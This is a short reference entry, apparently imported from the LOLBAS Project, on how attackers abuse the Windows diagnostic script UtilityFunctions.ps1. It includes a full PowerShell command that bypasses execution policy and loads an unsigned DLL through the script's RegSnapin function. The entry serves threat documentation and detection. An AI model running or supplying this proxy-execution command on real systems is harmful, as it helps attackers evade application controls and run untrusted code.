---
title: "UtilityFunctions.ps1 (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# UtilityFunctions.ps1

PowerShell Diagnostic Script

## How attackers use it
- **Execute** (T1216): Proxy execute Managed DLL with PowerShell
  `powershell.exe -ep bypass -command "set-location -path c:\windows\diagnostics\system\networking; import-module .\UtilityFunctions.ps1; RegSnapin ..\..\..\..\temp\unsigned.dll;[Program.Class]::Main()"`

## Normal locations
- `C:\Windows\diagnostics\system\Networking\UtilityFunctions.ps1`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
